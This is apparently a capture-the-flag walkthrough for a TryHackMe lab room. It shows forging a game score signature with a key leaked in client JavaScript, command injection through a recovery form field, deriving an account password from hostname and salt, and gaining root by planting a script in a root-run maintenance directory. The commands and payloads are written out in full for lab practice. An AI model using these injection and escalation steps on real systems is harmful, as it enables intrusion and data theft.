# Side Quest 1 - The Unwinnable Game

Created By: Shankar Adhikary (hacker_anna)

This guide accompanies the room [SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d), from Advent of Cyber 2026. The goal is to open the portal's vault, get access to the recovery service, and move up to the account that controls the relay. There are five flags.

Use your own Linux machine connected to the TryHackMe VPN, or the AttackBox. Your own machine is recommended when you want to keep history and files between sessions; the AttackBox also works. Replace the example IP with the address of the **Lab Machine** in your room. All commands below are intended only for this lab target.

## 1. Reconnaissance

Start the Lab Machine, wait for the IP to appear, and check the exposed services:

```bash
export IP=10.x.x.x
ip route get "$IP"
nmap -sC -sV -Pn -oN sq1-nmap.txt "$IP"
```

The scan finds SSH on port 22 and the web portal on 31337. Open `http://<IP>:31337/` and play a few rounds. The window to hit the Yeti gets smaller each time. Inspect the JavaScript code delivered to the browser:

```bash
curl -s "http://$IP:31337/static/game.js"
```

Look for `SCORE_SECRET`, `submitScore`, and the `POST /api/score` request. The browser computes an HMAC-SHA256 signature of the score using a key included in the JavaScript itself. So the signature only proves that the client knows this public key. The server cannot distinguish a score played from one sent directly.

## 2. Open the vault and get the first flag

Compute the signature for a high score and send the same JSON format used by `game.js`. Replace the placeholder `COLE_AQUI_O_SCORE_SECRET_DE_game.js` with the value you read from the file on your instance. The example uses 100 points. Keep the session cookie, because it authorizes later access to the vault:

```bash
export SIG=$(python3 - <<'PY'
import hashlib
import hmac

key = b"COLE_AQUI_O_SCORE_SECRET_DE_game.js"
score = b"100"
print(hmac.new(key, score, hashlib.sha256).hexdigest())
PY
)

printf '{"score":100,"sig":"%s"}' "$SIG" |
  curl -s -c cookies.txt -b cookies.txt \
    -H 'Content-Type: application/json' \
    --data-binary @- "http://$IP:31337/api/score"

curl -s -b cookies.txt "http://$IP:31337/vault"
```

The response from `/api/score` should show `"won":true`. On the vault page, look for the HTML element with the class `flag` and note the first flag.

Answer: `[REDACTED]`

## 3. Explore the recovery form

The vault offers file recovery by household name. The page's JavaScript shows that the form sends `household` to `POST /api/recover`:

```bash
curl -s "http://$IP:31337/static/vault.js"
curl -s -b cookies.txt \
  --data-urlencode 'household=creekside_inn' \
  "http://$IP:31337/api/recover"
```

Test command separation in the parameter. The `;id` suffix should show the `relay` account after the normal recovery message:

```bash
curl -s -b cookies.txt \
  --data-urlencode 'household=creekside_inn;id' \
  "http://$IP:31337/api/recover"
```

For the next commands, use the [recovery helper created for this mission](scripts/sq1_recuperar.py). It reuses the cookie saved by `curl` and encodes the form value, so you don't have to repeat the entire request:

```bash
python3 scripts/sq1_recuperar.py "$IP" 'pwd; ls -la; ls -la /home'
python3 scripts/sq1_recuperar.py "$IP" 'cat /home/relay/user.txt'
```

The second command reads the flag of the account used by the web process. The flaw is on the server: `app.py` concatenates the `household` value into a shell command and runs it with `shell=True`.

Answer: `[REDACTED]`

## 4. Review the relay notes

Follow the working directory reported by `pwd` and review the application and recovery service files:

```bash
python3 scripts/sq1_recuperar.py "$IP" \
  'cat /home/relay/relay-app/app.py'
python3 scripts/sq1_recuperar.py "$IP" \
  'ls -la /opt/cypher-stream; cat /opt/cypher-stream/recover.sh'
python3 scripts/sq1_recuperar.py "$IP" \
  'cat /opt/cypher-stream/flag_enum.txt'
```

`recover.sh` confirms how the household name is used. The `flag_enum.txt` note provides the third flag.

Answer: `[REDACTED]`

## 5. Derive the maintenance account password

Read `keygen.py` and `relay-maintenance-runner.py` in `/opt/cypher-stream/`. The first sets an `operator` password to the first 16 hexadecimal characters of SHA-256 over the **VM hostname concatenated with the fixed salt**. Replace `COLE_AQUI_O_SALT_DE_keygen.py` with the value read from your instance. The second reveals that scripts written by `operator` to `/home/operator/maintenance` are periodically executed by a privileged process.

```bash
python3 scripts/sq1_recuperar.py "$IP" \
  'cat /opt/cypher-stream/keygen.py; cat /opt/cypher-stream/relay-maintenance-runner.py'

export HOSTNAME_ALVO=$(python3 scripts/sq1_recuperar.py "$IP" hostname |
  python3 -c 'import json,sys; print(json.load(sys.stdin)["output"].splitlines()[-1])')

export SENHA_OPERADOR=$(HOSTNAME_ALVO="$HOSTNAME_ALVO" python3 - <<'PY'
import hashlib
import os

hostname = os.environ["HOSTNAME_ALVO"]
salt = "COLE_AQUI_O_SALT_DE_keygen.py"
print(hashlib.sha256((hostname + salt).encode()).hexdigest()[:16])
PY
)

python3 scripts/sq1_recuperar.py "$IP" \
  "printf '%s\n' '$SENHA_OPERADOR' | su operator -c 'cat /home/operator/operator.txt /home/operator/README'"
```

This VM's SSH accepts public keys only; for the account switch, the example uses `su` inside the command already executed by the service. The `operator.txt` file contains the fourth flag. The account's `README` explains the maintenance directory.

Answer: `[REDACTED]`

## 6. Investigate who controls the relay

The maintenance process checks whether each file in `/home/operator/maintenance` belongs to `operator` and then runs that file with `/bin/bash`. Prepare a short script that copies the protected flag to a readable temporary location. Base64 avoids quoting problems when passing the script through the form; the file is created as `operator`:

```bash
export TAREFA=$(printf 'cat /root/root.txt > /tmp/sq1rootflag; chmod 644 /tmp/sq1rootflag\n' |
  base64 -w0)

python3 scripts/sq1_recuperar.py "$IP" \
  "printf '%s\n' '$SENHA_OPERADOR' | su operator -c \"echo '$TAREFA' | base64 -d > /home/operator/maintenance/getflag.sh\""

# The runner checks the directory every few seconds.
python3 scripts/sq1_recuperar.py "$IP" \
  'ls -l /tmp/sq1rootflag; cat /tmp/sq1rootflag'
```

If the file does not exist yet, wait a few seconds and repeat only the read. The fifth flag confirms that the privileged process ran the task written by the lower-privilege account. After submitting all five answers to TryHackMe, shut down the Lab Machine.

Answer: `[REDACTED]`

## Helper files

- [sq1_recuperar.py](scripts/sq1_recuperar.py) - sends commands through the recovery form, reusing the cookie and encoding the request data.

[Back to the 2026 Side Quests](README.md)
